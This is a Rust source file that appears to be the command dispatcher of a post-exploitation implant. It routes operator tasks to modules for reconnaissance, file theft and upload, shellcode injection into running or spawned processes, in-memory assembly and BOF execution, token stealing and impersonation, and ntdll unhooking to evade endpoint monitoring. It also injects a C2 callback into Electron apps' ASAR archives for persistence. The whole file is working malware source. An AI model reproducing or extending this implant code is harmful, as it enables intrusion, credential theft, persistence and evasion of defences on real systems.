pub mod sitrep;
mod filesystem;
mod processes;
mod network;
pub(crate) mod registry;
mod token;
pub(crate) mod selfdestruct;
mod electron;
pub mod bof;
mod inject;
mod execute_assembly;
mod token_impersonate;

use shared::protocol::{Task, TaskOp, TaskResult};

pub fn dispatch(task: &Task) -> TaskResult {
    let (success, output) = match &task.op {
        TaskOp::SitRep => {
            let info = sitrep::collect();
            match serde_json::to_string_pretty(&info) {
                Ok(s) => (true, s),
                Err(e) => (false, format!("err: {e}")),
            }
        }

        TaskOp::ListDir { path } => filesystem::list_dir(path),

        TaskOp::Download { path } => filesystem::download(path),

        TaskOp::Upload { path, data } => filesystem::upload(path, data),

        TaskOp::ListProcesses => processes::list(),

        TaskOp::ListConnections => network::connections(),

        TaskOp::EnvVars => {
            // Environment variables via GetEnvironmentStringsW — benign API
            let vars: Vec<String> = std::env::vars()
                .map(|(k, v)| format!("{k}={v}"))
                .collect();
            (true, vars.join("\n"))
        }

        TaskOp::RegQuery { hive, path, value } => registry::query(hive, path, value.as_deref()),

        TaskOp::Whoami => token::whoami(),

        TaskOp::DomainInfo => network::domain_info(),

        TaskOp::ElectronScan => electron::scan::scan(),

        TaskOp::ElectronExec { exe_path, js_payload } => {
            electron::run_as_node::execute(exe_path, js_payload)
        }

        TaskOp::ElectronInject { app_dir } => {
            let callback = option_env!("C2_URL").unwrap_or("https://127.0.0.1:443/api/v1/health");
            let id = format!("{:08x}", rand::random::<u32>());
            electron::asar_inject::inject(app_dir, callback, &id)
        }

        TaskOp::ElectronRemove { app_dir } => {
            electron::asar_inject::remove(app_dir)
        }

        TaskOp::RunBof { bof_data, args } => {
            use base64::{engine::general_purpose::STANDARD as B64, Engine};
            match B64.decode(bof_data) {
                Ok(bof_bytes) => {
                    let arg_bytes = if args.is_empty() {
                        vec![]
                    } else {
                        B64.decode(args).unwrap_or_default()
                    };
                    bof::execute(&bof_bytes, &arg_bytes)
                }
                Err(e) => (false, format!("b64: {e}")),
            }
        }

        TaskOp::Shinject { shellcode, pid } => {
            use base64::{engine::general_purpose::STANDARD as B64, Engine};
            match B64.decode(shellcode) {
                Ok(sc) => inject::inject_into_pid(&sc, *pid),
                Err(e) => (false, format!("b64: {e}")),
            }
        }

        TaskOp::SpawnInject { shellcode, target } => {
            use base64::{engine::general_purpose::STANDARD as B64, Engine};
            match B64.decode(shellcode) {
                Ok(sc) => inject::spawn_and_inject(&sc, target),
                Err(e) => (false, format!("b64: {e}")),
            }
        }

        TaskOp::ExecuteAssembly { assembly, args, runtime } => {
            use base64::{engine::general_purpose::STANDARD as B64, Engine};
            match B64.decode(assembly) {
                Ok(asm_bytes) => execute_assembly::execute(&asm_bytes, args, runtime),
                Err(e) => (false, format!("b64: {e}")),
            }
        }

        TaskOp::StealToken { pid } => token_impersonate::steal_token(*pid),

        TaskOp::MakeToken { domain, user, password } => {
            token_impersonate::make_token(domain, user, password)
        }

        TaskOp::Rev2Self => token_impersonate::rev2self(),

        TaskOp::Unhook => {
            match crate::evasion::unhook::unhook_ntdll() {
                Ok(()) => (true, "ntdll .text restored from KnownDlls".into()),
                Err(e) => (false, format!("unhook: {e}")),
            }
        }

        // Sleep and Exit are handled in main.rs before dispatch
        TaskOp::Sleep { .. } | TaskOp::Exit => {
            (true, "handled".into())
        }
    };

    TaskResult {
        task_id: task.id.clone(),
        success,
        output,
    }
}
